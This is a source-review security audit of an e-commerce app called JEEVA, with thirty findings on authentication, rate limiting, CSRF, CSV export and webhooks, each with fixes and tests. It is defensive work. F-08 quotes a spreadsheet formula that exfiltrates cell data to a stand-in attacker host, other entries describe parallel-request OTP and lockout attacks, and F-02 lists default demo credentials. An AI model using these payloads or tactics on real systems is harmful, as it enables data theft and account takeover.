# JEEVA — Security Findings

Audit date: 2026-12-14 · Method: read-only source review (3 independent reviewers + secret scan) · **No code was changed in this audit.**
Severity: Critical / High / Medium / Low / Info. Line numbers refer to the current working tree.

| ID | Sev | Title | Status |
|---|---|---|---|
| F-01 | **High** | Email-verify and password-reset OTP brute force via parallel requests | MISSING control |
| F-02 | **High** | Demo accounts with known password can be seeded into production | PARTIALLY IMPLEMENTED |
| F-03 | Medium | No IP-based rate limiting on any public endpoint | MISSING |
| F-04 | Medium | Account lockout abuse can keep the owner or customers locked out permanently | PARTIALLY IMPLEMENTED |
| F-05 | Medium | Password lockout bypass via parallel requests | PARTIALLY IMPLEMENTED |
| F-06 | Medium | Account enumeration (timing + differing responses) | MISSING |
| F-07 | Medium | Password-reset OTP stored in plaintext in the `Notification` table | MISSING |
| F-08 | Medium | CSV / spreadsheet formula injection in 5 exports | MISSING |
| F-09 | Medium | Login CSRF on customer + admin login (no Origin check) | MISSING |
| F-10 | Medium | Stock alerts: unauthenticated and unverified, used to spam email/WhatsApp, overwrite subscribers | MISSING |
| F-11 | Medium | Staff (ADMIN) accounts have no second factor | MISSING |
| F-12 | Medium | Registration has no throttle (email bombing, quota burn) | MISSING |
| F-13 | Low | No Content-Security-Policy | MISSING |
| F-14 | Low | Upload trusts the client MIME type (no magic-byte check) | PARTIALLY IMPLEMENTED |
| F-15 | Low | Category create accepts any URL scheme; `bannerUrl` injected into CSS | PARTIALLY IMPLEMENTED |
| F-16 | Low | Admin free-text status notes visible to customers and tracking links | MISSING |
| F-17 | Low | Cart cookie survives logout; next user inherits or merges the cart | MISSING |
| F-18 | Low | Raw provider/DB error messages returned to the browser | PARTIALLY IMPLEMENTED |
| F-19 | Low | Shiprocket webhook authenticated by a static token only | IMPLEMENTED (provider limitation) |
| F-20 | Low | Webhook body read fully before the size check | PARTIALLY IMPLEMENTED |
| F-21 | Low | Logout and checkout routes lack Origin check | PARTIALLY IMPLEMENTED |
| F-22 | Low | One `AUTH_SECRET` reused for tracking tokens, TOTP and recovery codes; tracking tokens last 180 days | PARTIALLY IMPLEMENTED |
| F-23 | Low | bcrypt 72-byte truncation (limit counted in characters, not bytes) | PARTIALLY IMPLEMENTED |
| F-24 | Low | Audit IP falls back to the spoofable `X-Forwarded-For` | PARTIALLY IMPLEMENTED |
| F-25 | Info | Razorpay webhook not implemented (payments rely on the browser callback) | MISSING (Razorpay is OFF) |
| F-26 | Info | No customer "change password / sign out everywhere" | MISSING |
| F-27 | Info | Idempotency-key replay returns another order's tracking token | Low risk |
| F-28 | Info | Dependency audit not run (sandbox has no npm registry access) | BLOCKED |
| F-29 | Info | Local `.env` (git-ignored) has empty CRON_SECRET / RESEND key; EMAIL_FROM is a placeholder | Config |
| F-30 | Info | PostgreSQL RLS not used; vendor portal not built yet | N/A now |

---

## F-01 · High · OTP brute force via parallel requests
- **Where:** `src/app/api/customer/auth/password-reset/route.ts:25-27`, `src/app/api/customer/auth/verify-email/route.ts:31-34`.
- **Flaw:** the OTP row is loaded with `attempts < 5`, compared, and only then is `attempts` incremented. The compare is also `!==` (not constant-time).
- **Exploit:** the attacker requests a password reset for victim@x, then sends ~1,000 concurrent guesses at the 6-digit code. All run before any increment lands, and roughly 0.1% per batch can hit. Repeating within the 10-minute window gives account takeover. When one OTP reaches 5 failures, the query falls back to an older valid OTP.
- **Impact:** customer account takeover: orders, addresses, PII.
- **Fix:** reserve the attempt atomically before comparing (`updateMany({where:{id, attempts:{lt:5}}, data:{attempts:{increment:1}}})`; abort if count = 0). Invalidate all older OTPs when a new one is issued. Use `timingSafeEqual`. Add a per-IP limit (F-03).
- **Regression test:** 20 parallel wrong guesses produce at most 5 evaluated attempts. After 5, even the correct code is refused. An older OTP is not accepted after a newer one is issued.

## F-02 · High · Demo accounts in production
- **Where:** `prisma/seed.ts:11-27`; admin login does not check `isDemo` (`src/app/api/admin/auth/login/route.ts:53`).
- **Flaw:** the seed refuses only when `NODE_ENV==="production"`. Running `npm run db:seed` from a dev machine with the production `DATABASE_URL` creates `owner@jeeva.local` (SUPER_ADMIN), `manager@jeeva.local` (staff) and `customer@jeeva.local` with password `ChangeMe!Local123` (or `SEED_PASSWORD`).
- **Exploit:** the attacker logs in as `manager@jeeva.local`: staff, password only. Or as `owner@jeeva.local` and **enrols their own authenticator**, because 2FA is not yet enrolled on that account. That is full owner takeover.
- **Fix:** seed refuses any non-localhost `DATABASE_URL` (reuse `scripts/assert-local-db.mjs`). Login rejects `isDemo` users when `NODE_ENV=production`. Add a pre-launch query: `SELECT email FROM "User" WHERE "isDemo" OR email LIKE '%@jeeva.local'`.
- **Regression test:** seed with a remote host exits non-zero. Login of an `isDemo` admin in production returns 401.

## F-03 · Medium · No IP rate limiting
- **Where:** every public route (customer and admin login, register, verify-email, password-reset, two-factor, checkout quote and place-order, stock-alerts). No limiter exists in the codebase.
- **Exploit:** credential stuffing across thousands of accounts (per-account lockout doesn't help); coupon-code guessing via quote; OTP and email flooding.
- **Fix:** a shared limiter `src/lib/rate-limit.ts`. A PostgreSQL-backed fixed window (new table `RateLimitBucket`, additive migration) works across multiple instances without Redis. Keys: IP + route, and IP + account. Trust `X-Real-IP` only from the reverse proxy.
- **Test:** the 11th login from one IP within a minute gets 429; the limit is shared across two simulated instances.

## F-04 · Medium · Lockout abuse
- **Where:** `src/app/api/admin/auth/login/route.ts:70-83`, `src/app/api/customer/auth/login/route.ts:18-19`. `failedLoginCount` is reset only on success.
- **Exploit:** after the first 15-minute lock expires, the count is already ≥5, so **one** wrong password re-locks. A single request every 15 minutes keeps the owner out of admin indefinitely.
- **Fix:** reset the counter when a lock expires. Lock per (account + IP); the account-wide lock should trigger only on a very high threshold. Alert the owner.
- **Test:** after the lock expires, a single wrong attempt does not re-lock.

## F-05 · Medium · Parallel password guesses
- **Where:** same files. The lock is read, bcrypt runs, and only then is the counter incremented.
- **Fix:** increment atomically before bcrypt (`updateMany` with `failedLoginCount < 5`), plus F-03.
- **Test:** 20 parallel wrong logins produce at most 5 bcrypt evaluations.

## F-06 · Medium · Account enumeration
- **Where:** customer login skips bcrypt when the user is missing (`customer/auth/login/route.ts:14`) and returns 403 "verify email" before the password check (`:15`). Admin login does the same (`:53`). Register returns 409 (`register/route.ts:13`); verify-email returns 404 (`verify-email/route.ts:11`).
- **Exploit:** confirm which emails are customers or which address is the owner, then target phishing or stuffing.
- **Fix:** run a dummy bcrypt compare on unknown users; use identical messages and status codes; the register response says "check your email" in every case.
- **Test:** response body, status and approximate timing are the same for existing and non-existing emails.

## F-07 · Medium · Reset OTP in plaintext
- **Where:** `src/app/api/customer/auth/password-reset/route.ts:18` stores "Your password reset code is 123456" in `Notification.body`, and it is never cleared after sending.
- **Exploit:** anyone with DB, backup or log read access can take over accounts within the 10-minute window.
- **Fix:** send the reset email immediately (as verify-email already does) without persisting the code, or store a template and blank the body after sending.
- **Test:** after a reset request, no row in `Notification` contains the code.

## F-08 · Medium · CSV formula injection
- **Where:** `src/app/api/admin/orders/export/route.ts:7-9`, `src/app/api/admin/customers/export/route.ts:5`, `src/components/admin/InventoryOperationsClient.tsx:76`, `ReturnsOperationsClient.tsx:23`, `ShippingOperationsClient.tsx:18`.
- **Exploit:** a customer names themselves `=HYPERLINK("https://evil/?"&B2,"x")`. The owner opens the export in Excel, and data leaks or a phishing link appears.
- **Fix:** a single `csvCell()` helper that prefixes `'` when a cell starts with `= + - @`, tab or CR.
- **Test:** `csvCell("=1+1")` gives `"'=1+1"`; all exports use the helper.

## F-09 · Medium · Login CSRF
- **Where:** `src/app/api/customer/auth/login/route.ts:9`, `register`, `src/app/api/admin/auth/login/route.ts:25` have no Origin check. `request.json()` accepts a `text/plain` body, so a cross-site form can post.
- **Exploit:** the victim is silently logged into the attacker's account; addresses and orders they add are visible to the attacker.
- **Fix:** `isSameOriginRequest` on the login, register, logout and two-factor routes.
- **Test:** a POST with `Origin: https://evil.example` returns 403.

## F-10 · Medium · Stock-alert spam and overwrite
- **Where:** `src/app/api/customer/stock-alerts/route.ts:8`; sent by `src/app/api/cron/notifications/route.ts:63`.
- **Exploit:** subscribe any email or phone (WhatsApp opt-in) to many variants, so JEEVA sends them messages: harassment, plus WhatsApp quality-rating and cost damage. The upsert overwrites another subscriber's phone/userId.
- **Fix:** require a customer session (use the account email) or double opt-in; never overwrite another user's row; add an IP limit.
- **Test:** a guest POST returns 401; customer B cannot modify customer A's alert.

## F-11 · Medium · Staff without 2FA
- **Where:** `src/app/api/admin/auth/login/route.ts:118-125` completes staff sessions after the password alone.
- **Fix:** reuse the owner TOTP flow for ADMIN (enrol on first login) with a policy flag.
- **Test:** a staff session without the second factor cannot reach `/admin/orders`.

## F-12 · Medium · Registration throttle
- **Where:** `src/app/api/customer/auth/register/route.ts:16` sends an email for every new address.
- **Fix:** IP limit (F-03); a CAPTCHA (e.g. Cloudflare Turnstile) once spam appears.

## F-13 · Low · No CSP
- **Where:** `next.config.mjs:4-10`. Other headers are good: XFO DENY, HSTS preload, nosniff, Referrer-Policy, Permissions-Policy.
- **Fix:** CSP: `default-src 'self'; img-src 'self' https://res.cloudinary.com data:; media-src https://res.cloudinary.com; frame-ancestors 'none'; base-uri 'self'; form-action 'self'; object-src 'none'`. Scripts via nonce (Next 16 supports proxy-set nonces) or `'self' 'unsafe-inline'` first in report-only mode.
- **Test:** the response contains `Content-Security-Policy`; the storefront loads without console violations in report-only mode.

## F-14 · Low · Upload magic bytes
- **Where:** `src/app/api/admin/media/upload/route.ts:31-36` relies on `file.type` sent by the client. Mitigations: owner-only, Cloudinary re-processes files, no local writes.
- **Fix:** check signatures (JPEG `FFD8FF`, PNG `89504E47`, WebP `RIFF....WEBP`, MP4 `ftyp`, WebM `1A45DFA3`); drop the client filename; image dimension cap via Cloudinary `transformation`.
- **Test:** a `.jpg` containing HTML is rejected.

## F-15 · Low · Category URL scheme / CSS injection
- **Where:** `src/app/api/admin/categories/route.ts:173-174` (create has no scheme check; PATCH `[id]/route.ts:203` has one); `src/app/category/[slug]/page.tsx:85` puts `bannerUrl` inside CSS `url("…")`.
- **Fix:** apply the same `https:` validator on create; build CSS with `CSS.escape`-like quoting or use an `<img>`.

## F-16 · Low · Admin notes exposed
- **Where:** `src/app/api/orders/track/route.ts:168` returns `history` with admin free-text notes; same on `src/app/account/orders/[id]/page.tsx:7`.
- **Fix:** return status and date only, or a separate `customerNote`.

## F-17 · Low · Cart after logout
- **Where:** `src/app/api/customer/auth/logout/route.ts:9`; merge in `login/route.ts:42-43` doesn't check `guestCart.userId`.
- **Fix:** delete the `jeeva_cart` cookie on logout; merge only carts with `userId = null`.

## F-18 · Low · Raw errors to client
- **Where:** `src/app/api/customer/auth/register/route.ts:24-27`, `src/lib/customer-verification-email.ts:39`.
- **Fix:** generic message to the client; details only to the server log.

## F-19 · Low · Shiprocket static token
Shiprocket offers no HMAC signatures. Mitigations already present: constant-time check, idempotency, no status regression. **Add:** a long random token; reverse-proxy IP allow-list if Shiprocket publishes IPs; supplier accrual already waits for the return window, which also catches forged "delivered" events.

## F-20 · Low · Webhook body size
`src/app/api/webhooks/courier-tracking/route.ts:54-55`: check `content-length` before `request.text()`.

## F-21 · Low · Logout / checkout Origin
`customer/auth/logout`, `admin/auth/logout`, `checkout/place-order`, `checkout/quote`, `razorpay/create-order`: add `isSameOriginRequest`.

## F-22 · Low · Key separation
`src/lib/order-tracking.ts:7` uses `AUTH_SECRET` directly. Derive purpose-specific keys (HKDF: `tracking`, `totp`, `recovery`); shorten tracking-token validity to 60 days.

## F-23 · Low · bcrypt 72 bytes
Validate `Buffer.byteLength(password) <= 72` (customer register/reset, staff).

## F-24 · Low · Spoofable IP
`src/app/api/admin/auth/login/route.ts:95`: trust only `X-Real-IP` set by your proxy, never client `X-Forwarded-For`.

## F-25 · Info · Razorpay webhook
`verifyRazorpayWebhookSignature` (`src/lib/razorpay.ts:129`) is unused. Required **before** enabling online payment: a `/api/webhooks/razorpay` route with raw-body HMAC, event-id idempotency, and payment.captured / failed / refund.processed handling.

## F-26 · Info · Customer password change
No customer change-password or "sign out of all devices"; only reset does it.

## F-27 · Info · Idempotency replay
`src/app/api/checkout/place-order/route.ts:68-93`: match the cart token or user as well.

## F-28 · Info · Dependency scan BLOCKED
The sandbox cannot reach the npm registry. Run `npm audit --omit=dev` on your PC. Versions: next 16.5.1, prisma 6.19.3, bcryptjs 2.4.3, zod 4.

## F-29 · Info · Local `.env`
Git-ignored and **not** in git history (verified). Empty: CRON_SECRET, RESEND_API_KEY, all provider keys. EMAIL_FROM is a placeholder. Fine for local; production values belong only on the server.

## F-30 · Info · PostgreSQL RLS
JEEVA uses one application DB role and has **no vendor login yet**, so RLS adds no isolation today: every query is already scoped in code (verified: no IDOR found). **Recommendation:** design RLS together with the vendor portal (policy on `sellerId = current_setting('app.seller_id')` set per transaction, separate `jeeva_app` role without `BYPASSRLS`, admin/worker role with explicit bypass). Enabling it now risks breaking admin and background jobs with no security gain.
